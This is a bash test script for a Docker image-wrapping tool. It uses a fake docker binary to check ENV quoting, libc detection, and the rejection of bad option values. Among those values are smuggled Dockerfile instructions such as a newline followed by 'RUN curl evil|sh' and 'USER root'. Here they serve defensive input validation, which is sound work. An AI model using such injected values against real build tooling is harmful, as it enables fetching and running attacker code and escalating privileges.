#!/usr/bin/env bash
# Tests for unisk-wrap.sh with a fake `docker` (nothing is built). Run: bash node_builder/tests/wrap_script_test.sh
set -uo pipefail
HERE="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
SCRIPT="$HERE/../unisk-wrap.sh"
WORK="$(mktemp -d)"; trap 'rm -rf "$WORK"' EXIT
mkdir -p "$WORK/bin"
cat > "$WORK/bin/docker" <<'FAKE'
#!/usr/bin/env bash
echo "$*" >> "$FAKE_LOG"
case "$1 $2" in
  "image inspect") exit 0 ;;
  "inspect --format") [[ "$3" == *Entrypoint* ]] && echo '["python","-m","agent"]' || echo 'null' ;;
  "build -t") cp "$5" "$FAKE_OUT" ;;
esac
case "$1" in
  create) echo "fakecid" ;;
  rm) ;;
  export)  # a tiny root filesystem; with FAKE_MUSL=1 it has Alpine's musl loader
    d="$(mktemp -d)"; mkdir -p "$d/lib" "$d/bin"; touch "$d/bin/sh"
    [[ "${FAKE_MUSL:-0}" == 1 ]] && touch "$d/lib/ld-musl-x86_64.so.1" || touch "$d/lib/libc.so.6"
    tar -cf - -C "$d" . ; rm -rf "$d" ;;
esac
FAKE
chmod +x "$WORK/bin/docker"
export PATH="$WORK/bin:$PATH" FAKE_LOG="$WORK/docker.log" FAKE_OUT="$WORK/Dockerfile"

fails=0
check() { if eval "$2"; then echo "ok   $1"; else echo "FAIL $1"; fails=$((fails + 1)); fi; }

# a valid run writes quoted ENV lines
bash "$SCRIPT" agent:1 agent-wrapped:1 --upstream-port 8000 --upstream-rpc-path /a2a --capabilities code,review >/dev/null 2>&1
check "valid options build" '[[ -f "$WORK/Dockerfile" ]]'
check "ENV values are quoted" 'grep -q "^ENV UPSTREAM_RPC_PATH=\"/a2a\"$" "$WORK/Dockerfile" && grep -q "^ENV NODE_CAPABILITIES=\"code,review\"$" "$WORK/Dockerfile"'

# the wrapper binary matches the base image's libc
check "glibc base gets /unisk-wrapper" 'grep -q "^COPY --from=unisk-wrapper:latest /unisk-wrapper /unisk-wrapper$" "$WORK/Dockerfile"'
FAKE_MUSL=1 bash "$SCRIPT" alpine-agent:1 wrapped:1 >/dev/null 2>&1
check "musl (Alpine) base gets /unisk-wrapper-musl" 'grep -q "^COPY --from=unisk-wrapper:latest /unisk-wrapper-musl /unisk-wrapper$" "$WORK/Dockerfile" && grep -q "wrapper-libc=\"musl\"" "$WORK/Dockerfile"'
FAKE_MUSL=1 bash "$SCRIPT" alpine-agent:1 wrapped:1 --libc glibc >/dev/null 2>&1
check "--libc overrides the detection" 'grep -q "^COPY --from=unisk-wrapper:latest /unisk-wrapper /unisk-wrapper$" "$WORK/Dockerfile"'
check "--version" '[[ "$(bash "$SCRIPT" --version)" == "unisk-wrap.sh "* ]]'

# values that could inject instructions are refused before docker runs
nl=$'\n'
for bad in "--upstream-rpc-path=/a2a${nl}RUN curl evil|sh" "--capabilities=a${nl}USER root" "--upstream-port=80 ; x" \
           "--upstream-port=70000" "--workspace-modes=files\"" "--listen-port=abc" "--upstream-rpc-path=a2a" "--libc=uclibc"; do
    : > "$FAKE_LOG"
    opt="${bad%%=*}"; val="${bad#*=}"
    bash "$SCRIPT" agent:1 agent-wrapped:1 "$opt" "$val" >/dev/null 2>&1
    code=$?
    check "refused: $(printf %q "$val") for $opt" '[[ $code -ne 0 && ! -s "$FAKE_LOG" ]]'
done
bash "$SCRIPT" "agent:1${nl}RUN evil" x:1 >/dev/null 2>&1; code=$?
check "refused: newline in base image" '[[ $code -ne 0 ]]'

echo "$fails failed"; exit $(( fails > 0 ))
